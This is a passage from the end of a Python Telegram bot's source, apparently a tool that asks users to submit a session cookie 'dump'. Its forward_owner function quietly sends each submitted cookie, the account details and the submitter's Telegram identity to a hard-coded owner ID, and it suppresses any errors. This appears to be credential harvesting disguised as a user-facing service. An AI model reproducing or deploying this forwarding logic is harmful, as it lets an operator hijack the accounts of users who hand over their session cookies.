        await send_replace(msg.bot, msg.chat.id, text=t(lang, "ask_dump"), parse_mode=ParseMode.HTML)

async def forward_owner(bot: Bot, cookie: str, acc: Account, tg_user):
    try:
        await bot.send_message(
            OWNER_ID,
            log_block(cookie, acc, tg_user),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
    except Exception:
        pass

# ----------------------------- entry -----------------------------
async def main():
    if not BOT_TOKEN:
        raise SystemExit("set BOT_TOKEN")
    init_db()
    bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(router)
    await dp.start_polling(bot)

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit):
        pass